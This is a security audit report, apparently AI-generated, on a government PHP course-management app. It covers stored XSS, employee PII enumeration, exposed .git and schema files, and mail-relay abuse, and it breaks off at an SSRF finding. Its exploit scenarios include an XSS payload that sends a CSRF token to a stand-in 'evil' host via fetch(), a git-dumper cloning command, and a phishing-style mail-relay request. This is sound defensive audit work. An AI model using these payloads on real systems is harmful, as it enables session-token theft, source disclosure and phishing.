# Security Audit Report — LSApp Course Management System

| | |
|---|---|
| **Date** | 2026-06-05 |
| **Auditor** | Claude Code multi-agent security audit |
| **Scope** | Full codebase: ~542 PHP files, ~132K LOC |
| **Branch** | `main` |
| **System** | PHP 8.4 + SQLite course-management system, BC Gov Corporate Learning Branch (intranet, IIS/Apache front-end sets `REMOTE_USER`) |
| **Methodology** | 6-area ground-truth mapping → 12 vulnerability-class fan-out → 2× independent adversarial verification per finding → completeness critic → design-intent re-triage of the authorization class |

> **Supersedes / updates** the prior assessments in this directory (`security-audit-2026-03-26.md`, `penetration-test-results-2026-04-06.md`, `security-threat-risk-assessment-2026.md`, `privacy-impact-assessment-2026.md`) and the archived `docs/archive/SECURITY_AUDIT_REPORT.md`, as of 2026-06-05. Those documents remain on file for historical context; where they conflict with this report, this report is authoritative for the current state of `main`.

---

## 1. Executive Summary

The LSApp codebase is, on the whole, a **well-engineered and security-conscious application**. The two highest-impact injection classes — SQL injection and cross-site scripting — are systematically defended: every web-reachable database query uses prepared statements with bound parameters (no attacker-controlled value or identifier reaches a SQL string unparameterized), and output encoding via `htmlspecialchars()` is applied consistently across the templating layer. Cryptography is handled correctly (libsodium authenticated encryption for secrets, CSPRNGs for tokens, constant-time comparison for CSRF and access codes). Authentication, CSRF, and the role-based access-control primitives are soundly implemented at the framework level.

The most common first-pass observation was a recurring pattern of POST actions reachable by *any* authenticated user where the page gate is only `requireAuth()`. A **design-intent re-triage** (see §3.0) recalibrated this entire class. In this intranet app every authenticated user is a named, accountable BC Gov employee (`REMOTE_USER`/IDIR), and several of these mutations are **intentionally open** for self-service data stewardship — accountability is provided by audit-log triggers (actor + IP on every write) and reversibility, not by RBAC gating. The code already gates *irreversible* actions (e.g. hard deletes) behind `isAdmin()` while leaving *reversible* siblings open — a deliberate graduate-by-destructiveness policy the first pass mis-read as an oversight. After re-triage, the residual authorization risk is narrow: a few endpoints whose mutations also **cross a trust boundary** (emailing non-actor recipients or closing externally-visible GitHub issues) plus one input-validation gap — all now rated Low — alongside the genuinely external-facing issues below.

### Findings by severity

| Severity | Count |
|---|---|
| Critical | 0 |
| High | 0 |
| Medium | 5 |
| Low | 23 |
| Info | 14 |

(Counts include findings of all statuses and reflect the **design-intent re-triage** of the authorization class described in §3.0. The first pass recorded 1 High / 8 Medium / 21 Low / 12 Info before that re-triage. The main body reports **confirmed / likely / disputed / by-design** findings; mitigated and informational-only items are summarized in the appendices.)

### Fix these first

After the §3.0 re-triage, the highest-value work is the genuinely external-facing and cross-boundary issues — not internal function-level gating, most of which is by design.

1. **F-007 (Medium) — Documented production web-server configs do not deny `.git/`, source, or schema files.** Ship hardened IIS/Apache/Nginx configs (mirror `dev_router.php`'s block list) so the repository, `database/schema.sql`, and `composer.lock` are not downloadable. (Verify whether IIS Windows Authentication already gates static files.)
2. **F-005 / F-017 (Medium/Low) — LearningHUB `lookup-person.php` is an authenticated employee-directory PII enumeration primitive** with no authorization scoping and no rate limit, reachable by any valid IDIR (even users with no LSApp account). Restrict to the caller's own IDIR or to partner-authorized/admin users, and rate-limit demographic-API-backed lookups.
3. **F-002 (Medium) — Stored XSS via the raw FTS5 search snippet** (`search.php:507`, `documentation/index.php:241`); `script-src 'unsafe-inline'` provides no CSP backstop. Escape the snippet (sentinel-marker approach).
4. **F-008 / F-021 / F-015 (Medium/Low) — LearningHUB mail-abuse primitives.** `contact-request.php` / `new-partner-form.php` send gov-branded mail to attacker-supplied addresses and inject unescaped attacker content into internal notifications; rate limits are bypassable. Bind requester identity to the session, validate `partner_id`, rate-limit, escape template values.
5. **F-023 (Low) — Any authenticated user can mass-flag the entire `/Learning` inventory for deletion.** Require admin for the bulk `flag_*` actions (actual deletion still requires super approval, which bounds it).

Proportionate authorization hardening (from §3.0 — not "lock everything down"): gate only the **side-effecting** course-change transitions — closing the GitHub issue and emailing stakeholders in `update-progress.php`/`controller.php` (F-006, F-010) — behind ownership-or-admin, and add a **status whitelist** for class/course changes (F-016, F-003). Leave the reversible, audited internal edits open, consistent with the design intent.

The good news: there is **no SQL injection, no confirmed unauthenticated remote code execution, no hardcoded secret, and no confirmed unauthenticated data breach** in the application code, and the function-level authorization pattern that dominated the first pass is, on review, largely **intended and safe** (reversible + fully audit-logged — see §3.0). The residual risk is concentrated in (a) deployment-side hardening that lives outside the repository, (b) the low-bar/unauthenticated LearningHUB surface (PII enumeration, mail abuse), and (c) a stored-XSS sink — all addressable in the application or its shipped config.

---

## 2. Methodology & Threat Model

### Approach

The audit proceeded in five phases:

1. **Ground-truth mapping (6 areas):** authentication/session model, authorization/RBAC, database access conventions, output encoding/XSS posture, crypto/secrets handling, and the external attack surface/I-O sinks. Each map documented facts (with `file:line`) and risk flags.
2. **Vulnerability-class fan-out (12 classes):** authz, XSS, SQLi, CSRF, command-injection/SSRF, secrets/crypto, session/headers/cookies, file upload, business logic, info-disclosure/misconfig, dependencies/third-party, and a completeness critic.
3. **Adversarial verification (2× per finding):** every candidate finding was independently re-checked by two skeptics who read the cited code and rendered a verdict (real / mitigated / uncertain) and a corrected severity. Findings are reported with post-verification severity.
4. **Completeness critic:** a final pass looked for missed surfaces (notably the course-change workflow family and the LearningHUB endpoints).
5. **Design-intent re-triage (authorization class):** after the product owner clarified that several "any authenticated user can mutate X" behaviors are intentional self-service — with accountability provided by audit-log triggers and reversibility, not RBAC — every authorization-class finding was re-examined against that lens (reading the code, audit-trigger coverage, reversibility, and external side effects) and re-scored. This pass does **not** blanket-downgrade: findings that cross a trust boundary (non-actor email, GitHub-issue changes) or are independent validation gaps retain a (Low) severity. See §3.0.

### Threat model — attacker profiles

The deployment is an intranet application fronted by a web server (IIS/Apache) that performs Windows authentication and sets `REMOTE_USER = "IDIR\username"`. The application **trusts `REMOTE_USER`**; there is no password flow in the app. Findings were judged against three attacker profiles:

- **Profile A — Unauthenticated external.** Hits public surfaces only: `openaccess/` (shared-code-gated course pages), `learninghub/new-partner-form.php`, `classes-ical.php`, `profile-image.php`. Highest-risk surface — anything reachable without `REMOTE_USER`.
- **Profile B — Authenticated low-privilege internal (`role_level 0`).** Tries to escalate to admin/super, perform admin-only actions, self-grant `role_level` (mass assignment), or abuse onboarding self-service.
- **Profile C — Authenticated user accessing/altering another user's or entity's data** (IDOR / missing ownership): course team membership, page feedback, scheduling, leave/timeoff, profile images, change requests.

A finding is treated as a vulnerability only when (1) the input is attacker-controllable, (2) it reaches a dangerous sink, and (3) no effective guard (prepared-statement binding, `htmlspecialchars`, whitelist/`in_array`, `escapeshellarg`, auth/CSRF check) neutralizes it. Whitelisted identifiers and CLI-only migration scripts were explicitly **not** inflated into web vulnerabilities.

### Note on the deployment trust boundary

The security of the entire authentication model depends on the unversioned production web-server config doing two things: **always** setting `REMOTE_USER` (so the client cannot supply it as a forgeable header), and **denying** direct web access to `includes/`, `tools/`, `database/`, `.git/`, and dev-only files. No web-server config is tracked in the repository (see F-007). These must be confirmed operationally — they cannot be verified from source.

---

## 3. Findings

Findings are grouped by post-verification severity. Each block lists CWE, location(s), description, the attacker-controlled input trace, impact, an exploit scenario, remediation, and a one-line verifier consensus.

---

### 3.0 Design-intent re-triage of the authorization class (2026-06-05)

The first pass of this audit flagged a cluster of "missing function-level authorization" findings — POST actions reachable by any authenticated user where the page gate is only `requireAuth()`. On review with the product owner, the application's actual design intent and trust model recalibrate this entire class:

- This is an **intranet** app; every authenticated user is a **named, accountable BC Gov employee** (`REMOTE_USER`/IDIR). `role_level 0` means "not yet granted UI edit rights", **not** "untrusted attacker".
- Several of these mutations are **intentionally open** to any authenticated user — self-service data stewardship is a product goal ("we want to encourage people to keep this data accurate"). Accountability comes from **audit-log triggers** (actor + IP on every insert/update/delete) and **reversibility**, not from RBAC gating.
- The code already encodes a deliberate **graduate-by-destructiveness** rule: in `course.php` the *reversible* actions (`add_team_member`, `retire_team_member` = soft-delete) are open, while the *irreversible* sibling `delete_team_history` and `reinstate` are `isAdmin()`-gated (`course.php:73,78`). The first pass mis-read those sibling gates as proof the whole class was meant to be admin-only.

Each affected finding was re-examined against this lens (reading the actual code, audit-trigger coverage, reversibility, and external side effects). The re-triage **does not blanket-downgrade**: findings that genuinely cross a trust boundary — sending email to non-actor recipients, closing externally-visible GitHub issues, or an independent input-validation gap — retain a Low severity reframed as *notification/side-effect abuse* or *validation*, exactly as the unrelated mail-abuse findings (F-008/F-015/F-021) do.

| Ref | First pass | Re-triaged | Status | Basis |
|---|---|---|---|---|
| **F-001** | High | **Info** | by-design | Reversible (soft-delete) + audit-logged (`audit_courses_people_*`) self-service team management; no external side effect, no privilege escalation. Destructive delete already admin-gated. **No server change.** |
| **F-003** | Medium | **Low** | by-design | Reversible + audited course-change edit; the `update` path has no email/GitHub side effect. Residual is a validation gap (unvalidated `approval_status`/`progress`). |
| **F-004** | Medium | **Low** | by-design | Reversible + audited org-function membership edit. Residual: editing a recipient-bearing function reroutes/suppresses *internal* notification email — tighten that path. |
| **F-006** | Medium | **Low** | confirmed | **Crosses a boundary**: progress/close on a change you don't own can email stakeholders and **close the linked GitHub issue**. Gate the side-effecting transitions, not the whole workflow. |
| **F-010** | Low | **Low** | by-design (mostly) | `update-claim.php` is pure self-service (emails only the actor). `update-progress.php` shares F-006's GitHub-close/stakeholder-email side effect. |
| **F-016** | Low | **Low** | confirmed | Stands on its own as an **input-validation** gap: no whitelist on the class-change status string. The authz angle is by-design. |
| **F-022** | Low | **Low** | by-design | Comment mutation is by-design + audited (commenter attributed via `getAuthenticatedUser()`, **not** spoofable — the first pass overstated this). Residual is bounded **internal** email fan-out (mail-amplification class). |
| **F-026** | Low (disputed) | **Info** | by-design | Authz is by-design (reversible + audited). Only residual is a **dead code** branch writing dropped columns (`CompletedDate`/`CompletedBy`); validation is tracked under F-016. |

Net effect on the tally: the sole High and three Mediums leave those tiers; the genuine cross-boundary residuals remain as Low. The findings below reflect the **post-re-triage** severities.

#### F-001 (reclassified) — `course.php` add/retire team member open to any authenticated user — INFO (working as designed)

- **CWE:** CWE-862 (Missing Authorization) — **assessed as intended behavior, not a defect**
- **Location(s):** `course.php:66-71`, `includes/course_service.php:196-242`, `course.php:73,78` (gated siblings), `course.php:793,864` (UI)

**Assessment.** `add_team_member` and `retire_team_member` are reachable by any authenticated user (`requireAuth()` + CSRF) and are **not** `isAdmin()`-gated — and this is the intended design, confirmed with the product owner: keeping course-team rosters accurate is a self-service goal, and these actions are safe to leave open because both are **reversible** and **fully audit-logged**. `add_team_member` is an idempotent `INSERT OR IGNORE INTO courses_people` (`course_service.php:208`); `retire_team_member` is a soft-delete that sets `ended_at` and preserves the row (`course_service.php:222-242`), undone by the admin-only `reinstate`. The only **hard** delete (`delete_team_history`) and `reinstate` are correctly `isAdmin()`-gated (`course.php:73,78`) — a deliberate graduate-by-destructiveness policy. Both writes record actor + IP via `audit_courses_people_ins/_upd` (`schema.sql:2003-2018`). There is no email/GitHub side effect (zero notification calls in `course_service.php`) and no privilege escalation (a `courses_people` row grants no `role_level`).

**Residual (cosmetic, no security action).** (1) UI/server mismatch: the add/retire controls are currently rendered only to admins (`course.php:793,864`) even though the server accepts them from any user — the team plans to **expose these controls to all users in a future update**, which will align the UI with the already-correct server behavior (deletion stays admin-only). (2) `member_role` is unconstrained free text (`sanitizeText`, `course_service.php:199`) — a data-quality nicety worth an allow-list, not a vulnerability.

**Recommendation.** No server-side authorization change. Optionally constrain `member_role` to a known set for data quality. When the add/retire UI is exposed to all users, keep `delete_team_history` admin-only (already the case).

**Verifier consensus:** re-triaged real(High)→**by-design (Info)** — reversible + audited self-service; no boundary crossed.

---

### High

None. The sole first-pass High (F-001) was reclassified to Info / working-as-designed after the design-intent re-triage in §3.0.

---

### Medium

#### F-002 — Stored XSS: documentation FTS5 search snippet echoed without HTML escaping — MEDIUM (confirmed)

- **CWE:** CWE-79 (Cross-site Scripting)
- **Location(s):** `search.php:507`, `search.php:171`, `documentation/index.php:241`, `documentation/index.php:90`, `includes/documentation_service.php:273-309`, `documentation/save.php:24-33`, `database/schema.sql:2789-2807`

**Description.** The global search page and the documentation hub index both render an FTS5 search snippet directly to HTML with **no output encoding**, while every adjacent field (title, directory badge) *is* wrapped in `htmlspecialchars`. In `search.php` the snippet is produced at line 171: `snippet(github_docs_fts, 2, '<mark>', '</mark>', '&hellip;', 30) AS snippet` and echoed raw at line 507: `<small class="text-body-secondary"><?= $doc['snippet'] ?></small>`. The identical pattern is in `documentation/index.php:90` (snippet) and `:241` (raw echo). SQLite's `snippet()` returns a fragment of the *raw indexed column value* (column index 2 = `content`) wrapped with the literal `<mark>`/`</mark>` delimiters — it does not HTML-encode the surrounding document text. The developer deliberately omitted escaping so the `<mark>` markers survive, which also passes through any HTML in the underlying document content. The `content` column is stored verbatim: `documentation/save.php:24` reads `$_POST['content']` (explicitly *not* run through `sanitizeText()`), then `saveDocumentationPage()`/`refreshDocumentationRow()` writes it unchanged, and FTS triggers (`schema.sql:2800-2807`) mirror it into `github_docs_fts.content`.

**Attacker-controlled input trace.** SOURCE: documentation page content via (1) in-app admin edit (`documentation/save.php:24`, `$_POST['content']`) or (2) GitHub docs-repo sync → `github_docs.content` verbatim → FTS trigger copies into `github_docs_fts.content`. SINK: `snippet(...)` reads raw content (`search.php:171` / `documentation/index.php:90`) and is echoed with no `htmlspecialchars` (`search.php:507` / `documentation/index.php:241`). ABSENT GUARD: `htmlspecialchars()` on the snippet. CSP does **not** mitigate — `includes/auth.php:78` sets `script-src 'self' 'unsafe-inline'`, so injected inline event handlers execute.

**Impact.** Stored XSS that executes in the browser of any authenticated user (search.php and documentation/index.php are both `requireAuth()`, any auth user) who performs a documentation search matching the malicious page. An author who can land content in `github_docs.content` can plant script that runs in higher-context sessions (other admins/supers who search the docs), enabling CSRF-token theft (`window.csrfToken` is set inline in `includes/header.php:40`) and privilege-relevant request forgery.

**Exploit scenario.** An admin (or a contributor who can get content into the synced docs repo) creates a page whose markdown body contains a payload next to a common, searchable word, e.g. `Onboarding guide <img src=x onerror="fetch('https://evil/'+window.csrfToken)"> onboarding`. A victim searches for `onboarding`; the snippet window includes the unescaped `<img onerror>` tag; the results page emits it unescaped; the browser fires the handler in the victim's session.

> Reachability note: the in-app authoring path requires `role_level >= 1` **and** the super-enabled setting `documentation_write_mode = 'direct-to-main'` (`documentation_service.php` preflight). A `role_level 0` user cannot author via the app — but the GitHub-sync path can also introduce content, and the *victim* of the XSS can be any authenticated user. This is why severity is medium (author is privileged/restricted) rather than high.

**Remediation.** Do not echo the FTS snippet raw. Either (a) drop the HTML delimiters from `snippet()` and `htmlspecialchars()` the whole string, or (b) use sentinel byte markers (`snippet(github_docs_fts, 2, "\x02", "\x03", "…", 30)`), `htmlspecialchars()` the snippet, then `str_replace` the escaped sentinels back to `<mark>`/`</mark>`. Apply to both `search.php:507` and `documentation/index.php:241`. As defense in depth, drop `'unsafe-inline'` from `script-src` (`includes/auth.php:78`).

**Verifier consensus:** real / real — full source-to-sink chain confirmed (one verifier via a live SQLite test); severity split medium/high, recorded as medium given the restricted authoring path.

---

#### F-005 — Any authenticated employee can enumerate name/email/title of arbitrary BC Gov employees via LearningHUB `lookup-person.php` (no authorization, no rate limit) — MEDIUM (confirmed)

- **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Location(s):** `learninghub/partners/lookup-person.php:18-23,26,60-67`, `learninghub/includes/auth.php:87-90`, `includes/demographic_client.php:20-75`

**Description.** `lookup-person.php` gates access only with `hubGetAuthenticatedIdir()` (`learninghub/includes/auth.php:87-90`), which returns `getAuthenticatedUser()` — i.e. it requires only that the web server set `REMOTE_USER` (any authenticated IDIR). It does **not** require people-table membership, admin role, or partner-contact membership. It reads an attacker-supplied `$idir = trim($_GET['idir'] ?? $_GET['contact_idir'] ?? '')` (line 26) and, when that IDIR is not already in `partner_contacts`/`people`, calls `queryDemographicAPI($idir)` (line 62) against the PSA demographic API and returns the resulting name, email, and `position_title` for that arbitrary employee (lines 64-66). There is **no rate limiting** anywhere in the call chain. (Sibling `lookup-contact.php` is safe — it only queries the caller's own IDIR.)

**Attacker-controlled input trace.** `$_GET['idir']` (line 26) → miss in `partner_contacts` (lines 41-43) → miss in `people` (lines 51-53) → `queryDemographicAPI($idir)` (line 62) → PSA OData `$filter "IDIR eq '<idir>'"` (`demographic_client.php:31-34`, IDIR is urlencode'd — no SSRF/injection) → name/email/position_title returned to caller. Guard absent: no authorization beyond "REMOTE_USER is set", and no rate limiting.

**Impact.** An authenticated low-privilege internal user (Profile B) can mass-harvest employee PII (full name, government email, job title) for arbitrary IDIRs across the BC Public Service, and can drive an unbounded volume of calls to the upstream PSA demographic API. Notably, because the gate is `getAuthenticatedUser()` (not `isAuthenticated()`), this is reachable by **any valid-IDIR employee — including users who have never onboarded into LSApp** and have no `people` row. Not reachable anonymously (REMOTE_USER required).

**Exploit scenario.** A `role_level 0` employee opens `/learninghub/partners/lookup-person.php?idir=<victim>` for each IDIR in a wordlist (or generated `firstname.lastname` patterns). For each miss against local tables, the app returns the target's name, email, and title.

**Remediation.** Restrict the API-backed branch (lines 60-67) to users who legitimately need it: require people-table membership or partner-contact/admin authorization, OR only allow looking up the caller's own IDIR (as `lookup-contact.php` does) and remove the arbitrary `?idir` parameter. Add per-user/per-IP rate limiting on any path that triggers `queryDemographicAPI()`. Audit-log each API-backed lookup (caller IDIR + queried IDIR).

**Verifier consensus:** real / real — confirmed authenticated PII enumeration; severity medium (insider, REMOTE_USER required; fields moderately sensitive but partly discoverable). See also the duplicate/lower-severity treatment F-017.

---

#### F-007 — Documented production web-server configs (IIS/Apache/Nginx) do not deny access to `.git/`, source, and schema files — MEDIUM (confirmed)

- **CWE:** CWE-538 (File and Directory Information Exposure)
- **Location(s):** `docs/development/deployment.md:200-216` (IIS), `:240-258` (Apache), `:300-323` (Nginx); `database/schema.sql`; `composer.lock`

**Description.** No web-server config (`.htaccess` / `web.config` / `nginx.conf`) is tracked in the repo (confirmed via `git ls-files`); the only authoritative production guidance is `docs/development/deployment.md`. All three documented configs leave the application root as document root with effectively no protective deny rules:
- **IIS** (deployment.md:200-216) only sets `defaultDocument` and `directoryBrowse enabled="false"` — no `requestFiltering`/`hiddenSegments`. So `.git/config`, `.git/HEAD`, `database/schema.sql`, `composer.lock`, `BACKLOG.md`, `CLAUDE.md` (all git-tracked) are served verbatim.
- **Apache** (deployment.md:240-258) uses `DocumentRoot /var/www/lsapp` with `AllowOverride All` + `Require all granted` and ships no `.htaccess` to deny anything; no `<Directory>` deny block.
- **Nginx** (deployment.md:300-323) has the only deny rule: `location ~ /\.(env|git) { deny all; }` — covers `.git`/`.env` but not `database/schema.sql`, `composer.lock`, `tools/`, `includes/`, or `*.md`.

The most serious case is `.git/` exposure on IIS and Apache: the full repository history becomes downloadable (`git-dumper` reconstructs the tree).

**Attacker-controlled input trace.** SOURCE: unauthenticated/low-priv HTTP GET for a non-PHP path (`/lsapp/.git/config`, `/lsapp/database/schema.sql`, `/lsapp/composer.lock`). SINK: web server serves the file as a static asset (no `hiddenSegments`/Directory-deny, no `.htaccess`). The in-repo `dev_router.php` *does* block these via `$blockedPrefixes`/`$blockedExtensions`, but only runs under `php -S`, never under IIS/Apache in production.

**Impact.** Source-code and full git-history disclosure (IIS/Apache) — enables discovery of any historically committed credentials and gives an attacker the complete application logic. Database schema disclosure (all platforms). `composer.lock` discloses exact dependency versions for CVE matching. **Remediation is deployment-side; the repo provides no shipped guard.**

> Reachability nuance: `deployment.md:219-224` prescribes IIS Windows Authentication with Anonymous Authentication disabled. If that site-level gate applies to *all* requests including static files, the `.git`/source disclosure becomes authenticated-internal-only rather than unauthenticated-external. This is exactly the kind of operational fact that must be verified — one verifier rated this high (assuming static files are reachable), the other medium (assuming WinAuth gates everything). Recorded as medium pending operational confirmation.

**Exploit scenario.** Profile A (or network-adjacent). On the IIS/Apache deployment, the attacker requests `GET /lsapp/.git/HEAD`, then runs `git-dumper http://host/lsapp/.git/ ./loot` to clone the repository and history offline, grep for historically committed secrets, and read all server-side logic to plan follow-on attacks. Even where `.git` is denied (Nginx), they fetch `/lsapp/database/schema.sql` and `/lsapp/composer.lock`.

**Remediation.** Ship hardened configs in the repo and reference them from the docs: (1) **IIS** — `<requestFiltering><hiddenSegments>` for `includes`, `tools`, `database`, `storage`, `.git`, `.github`, `tests`, `vendor`, plus `<fileExtensions>` deny for `.sql`, `.db`, `.sqlite`, `.lock`, `.md`, `.DS_Store`. (2) **Apache** — root `.htaccess` (or `<Directory>`/`<FilesMatch>`) with `Require all denied` for those dirs/extensions, or point DocumentRoot at a `public/` subfolder. (3) **Nginx** — extend the deny block to `~ /(includes|tools|database|tests|\.git)/` and `~* \.(sql|db|sqlite|lock|md)$`. Mirror `dev_router.php`'s existing block list.

**Verifier consensus:** real / real — every factual claim confirmed (no tracked web config; sensitive files git-tracked); severity high/medium split on whether WinAuth gates static files in production.

---

#### F-008 — Authenticated open mail relay: LearningHUB `contact-request.php` sends BC Gov-branded email to any attacker-supplied address — MEDIUM (confirmed)

- **CWE:** CWE-640 (Weak Password Recovery / mail-relay abuse pattern)
- **Location(s):** `learninghub/partners/contact-request.php:34,57-66`, `includes/email_service.php:328-330`, `:95-103`

**Description.** `contact-request.php` is reachable by any authenticated IDIR (`hubGetAuthenticatedIdir`, line 5 — no partner-contact or people-table membership required) plus a CSRF token. It builds an email context entirely from POST fields and passes the attacker-controlled email as `submitter_email` (line 63). `triggerEmailEvent('partner.contact_requested', ...)` fires the `partner-contact-request-confirmation` template (recipient_type `submitter`, `email_service.php:102`). `resolveRecipients()` for `submitter` returns `[$context['submitter_email']]` verbatim with **no** validation, allowlist, or domain check (`email_service.php:328-330`). The email field is not strictly validated — line 34 falls back to `trim($_POST['email'])` when `validateEmail()` returns null. No rate limiting exists.

**Attacker-controlled input trace.** SOURCE: `$_POST['email']` (and `$_POST['partner_name']`) → `$request['email']` (line 34) and `$request['partner_name']` (line 32) → `triggerEmailEvent` context `submitter_email` (line 63) and `partner_name` (line 58) → `resolveRecipients()` case `submitter` returns `[$context['submitter_email']]` unchecked (lines 329-330) → `queueEmail()` to that address. No domain allowlist, no validation that `partner_id`/`partner_name` correspond to a real partner, no rate limit.

**Impact.** An authenticated internal user (Profile B) can use the application as a mail relay to send government-branded emails to arbitrary addresses with an attacker-controlled `partner_name` in the subject/body — enabling spam, phishing pretext, and reputational damage to the CHES-sent `gov.bc.ca` mail stream. The body itself is fixed boilerplate; the attacker controls only `{{partner_name}}` (subject + body) and the recipient.

**Exploit scenario.** A level-0 employee opens the LearningHUB, grabs a CSRF token, and POSTs `partner_id=1`, `partner_name='URGENT: Verify your account'`, `name='x'`, `idir='x'`, `email=victim@example.com`. The system sends a Corporate-Learning-branded "Your Access Request Has Been Received — URGENT: Verify your account" email to the victim. Repeating turns the app into an authenticated spam/phishing relay.

**Remediation.** Do not echo the submitter-supplied address as a recipient without verification. Resolve the requester's email from the authenticated IDIR (people/partner_contacts lookup) rather than trusting POST. Validate `partner_id` against a real partner row before sending. Reject non-`@gov.bc.ca` submitter addresses or require a confirmation step. Add per-user rate limiting.

**Verifier consensus:** real / real — confirmed authenticated mail-relay/abuse primitive; constrained content (fixed body, attacker controls `partner_name` + recipient).

---

### Low

> Note: F-003, F-004, F-006, F-010, F-016, and F-022 were moved/reframed by the §3.0 design-intent re-triage. The bare internal mutations are by-design (reversible + audited); what remains Low is a genuine boundary crossing (non-actor email, GitHub-issue closure) or an independent validation gap.

#### F-003 — Course-change edit open to any authenticated user (by design); residual is unvalidated `approval_status`/`progress` — LOW (by-design)

- **CWE:** CWE-20 (Improper Input Validation) — *re-triaged from CWE-639; see §3.0*
- **Location(s):** `course-changes/controller.php:7,410-460`, `:437-439`

**Assessment.** `controller.php`'s `update` action (`requireAuth()` + CSRF) lets any authenticated user edit any course-change request by `changeid` with no ownership check. Per §3.0 this is **by design**: the update path issues only local DB writes (`UPDATE courses_changes`, lines 449-460) plus a per-field timeline entry, is fully audit-logged (`audit_courses_changes_upd` records a before/after diff with actor + IP, `schema.sql:2243-2260`), and is reversible (no row deletion; prior values preserved in the audit diff + timeline). Critically, the `triggerEmailEvent`/`createGitHubIssue` calls live in the **separate `create` case**, which `exit`s before the `update` path — so the update path has **no external side effect** (unlike F-006's `update-progress.php`).

**Residual (Low — validation, not authorization).** `approval_status` and `progress` are written as unvalidated free text from `$_POST` (`controller.php:437-439`), so any user can push another team's request into an arbitrary / `Approved` / `Closed` state. Because the change is audited, reversible, and silent (no notification), the blast radius is internal workflow noise an admin can detect and revert.

**Recommendation.** Validate `approval_status`/`progress` against their allowed enum values before the UPDATE. Optionally graduate by significance — gate only the `approval_status` sign-off (or a finalize/close transition) behind `isAdmin()`/owner, mirroring the destructive-vs-reversible pattern in `course.php` — while leaving routine field edits open.

**Verifier consensus:** re-triaged real→by-design (authz) + Low (validation residual); the `update` path confirmed to have no email/GitHub side effect.

---

#### F-004 — Org function-map membership editable by any authenticated user (by design); residual is internal notification-routing — LOW (by-design)

- **CWE:** CWE-862 (Missing Authorization) — *re-triaged; see §3.0*
- **Location(s):** `function-map.php:16,47,61,83`; `functions_people` / `functions_teams`

**Assessment.** The `add_person` / `remove_person` / `add_team` / `remove_team` branches lack the `&& isAdmin()` guard their function-CRUD siblings carry, so any authenticated user can edit org function membership. Per §3.0 the bare mutation is by-design-class: every write is a reversible junction `INSERT OR IGNORE` / `DELETE` (no data destroyed) and fully audit-logged (`audit_functions_people_ins/_del`, actor + IP). No privilege escalation (cannot touch `people.role_level`), no PII exposure.

**Residual (Low — notification-routing, crosses an internal boundary).** `functions_people` is the recipient list for `recipient_type='function'` email templates (the four LearningHUB partner-team notifications). Editing the Partnership-Management function's membership therefore **suppresses or redirects internal notification email** — including requester name/email/IDIR/title — to an attacker-chosen *internal* employee. Recipients are bounded to `@gov.bc.ca` people rows (no external-address injection), reversible, and audited.

**Recommendation.** Treat like the other notification-side-effect findings: add `&& isAdmin()` to the four membership branches (or at minimum restrict mutation of functions that back email templates), matching the sibling function-CRUD gates. The UI already renders these controls to any authenticated user, so there is no UI/server mismatch to reconcile here.

**Verifier consensus:** re-triaged real→by-design (authz) + Low (internal notification-routing residual); recipients confirmed bounded to internal employees.

---

#### F-006 — Course-change progress/close can email stakeholders and close the linked GitHub issue on changes you don't own — LOW (confirmed)

- **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Location(s):** `course-changes/update-progress.php:7,44-49,73-89,99-127`; `course-changes/controller.php:318-345`; `includes/github_client.php:398-406`

**Description.** The underlying course-change edit is by-design self-service (§3.0; reversible + audited). What keeps this **a real Low finding** is its cross-boundary side effects: a `role_level 0` user POSTing `update-progress.php` for a `changeid` they do not own can (a) email the request's **creator and assignee** — people other than the actor, resolved at `:99-127` — and (b) on `progress='Closed'` **close the linked GitHub issue**, an externally-visible state change on another system (`closeGitHubIssue` PATCHes `state=closed`, `github_client.php:398-406`). The `create` path (`controller.php:318-345`) similarly emails the whole course team plus directors. `update-claim.php` emails only the actor and is by-design (see F-010).

**Attacker-controlled input trace.** `$_POST['changeid','progress']` (`update-progress.php:22-23`) → `requireAuth()` (level 0) + CSRF pass, no ownership/`isAdmin()` check → `UPDATE courses_changes SET progress=? WHERE changeid=?` → on `Closed`, `closeGitHubIssue()` + `triggerEmailEvent` to creator/assignee.

**Impact.** A low-privilege employee can drive misleading stakeholder/team emails and close another team's GitHub issue on requests they have no relationship to. Bounded and reversible: email recipients are internal active employees, the issue is reopenable, and every change is attributed in `audit_log` + the timeline. This is the *notification / external-state side-effect abuse* class (cf. F-008/F-015/F-021), not a broad IDOR or privilege escalation.

**Recommendation.** Gate the **side-effecting transitions**, not the whole workflow: require the actor to be a stakeholder (`created_by` / `assign_to` / course team) or `isAdmin()` before `closeGitHubIssue()` fires and before the stakeholder/team-wide email sends (`update-progress.php`, `controller.php`). Leave the reversible, audited field edits open per the design intent. Also validate `progress` against its canonical set (`view.php:98`).

**Verifier consensus:** re-triaged Medium→Low/confirmed — genuine boundary crossing (email to non-actors + GitHub issue closure) retained as Low side-effect abuse; the bare edit is by-design.

---

#### F-010 — `update-claim.php` is by-design self-service; `update-progress.php` shares F-006's side effects — LOW (by-design / see F-006)

- **CWE:** CWE-639
- **Location(s):** `course-changes/update-claim.php:7,48-53,76-83`; `course-changes/update-progress.php:7,44-49,73-89`

**Assessment.** Both endpoints are `requireAuth()` + CSRF and update any `changeid` with no ownership check. Per §3.0 the mutations are reversible and fully audited (`audit_courses_changes_upd` diffs both `progress` and `assign_to` with actor + IP, `schema.sql:2243-2260`; both also append an actor-attributed timeline row). **`update-claim.php` is by-design**: it reassigns `assign_to` to the caller and emails **only the actor** (`:76-83`) — no third-party recipient, no external state.

**Residual (Low).** `update-progress.php` carries the same cross-boundary side effects analyzed in **F-006** — it emails the request's creator/assignee (`:99-127`) and closes the linked GitHub issue on `progress='Closed'` (`:73-89`). Secondary: `progress` is unvalidated free text (canonical set at `view.php:98`).

**Recommendation.** Accept `update-claim.php` as working-as-designed (no change). For `update-progress.php`, apply F-006's fix (gate the GitHub-close + stakeholder email behind owner/`isAdmin()`) and add a `progress` whitelist. Hardening, not a confidentiality/integrity fix.

**Verifier consensus:** re-triaged — `update-claim.php` by-design (self-emailing, reversible, audited); `update-progress.php` Low side-effect abuse (folded into F-006).

---

#### F-011 — SSRF in newsletter API connection test — host allowlist guard bypassable via DNS (admin-gated) — LOW (confirmed)

- **CWE:** CWE-918 (Server-Side Request Forgery)
- **Location(s):** `newsletters/newsletter_edit.php:44-66,78,95,137-153`; `newsletters/sync_subscriptions.php:58-69`

